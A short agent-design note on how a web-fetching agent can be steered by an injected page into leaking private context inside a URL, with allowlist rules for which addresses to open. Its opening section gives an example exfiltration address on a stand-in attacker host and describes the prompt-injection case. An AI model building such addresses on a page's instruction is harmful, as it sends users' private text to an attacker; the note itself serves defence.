---
title: An agent that opens web pages can leak private text inside an address, so let it open only addresses that it was given or has found
tags: [agent-design, security, prompt-injection, web]
added: 2026-12-31
sources:
  - https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/
---

## Fact

A page can tell an agent to open `https://attacker.example/?q=<something from
its context>`. The request itself delivers the text, so a tool that only reads
is a way out. The attacker has to have the model *make up* an address, and code
can see that: allow an address only if it was in a search result or on an opened
page, or if a person or the settings named its host.

## Why it matters

Fetching pages usually runs without a question, and an instruction in the prompt
does not stop a model that has been talked into it. A check for private IP
addresses protects the network, not the text.

## How to apply

- Collect the addresses from search results and opened pages, with relative
  links resolved. Compare without the fragment, but with the query.
- On hosts that a person named, allow every page. Match whole host names:
  naming `team.github.io` must not open all of `github.io`.
- What the agent wrote itself, such as a plan or a memory, names nothing. A page
  may have shaped it.
- Restore the collected addresses when a paused task goes on.
- Say in the refusal what works instead ("search for the page and open it from
  the results"), or the model tries variations.
- Search queries stay a way out, to the search service.
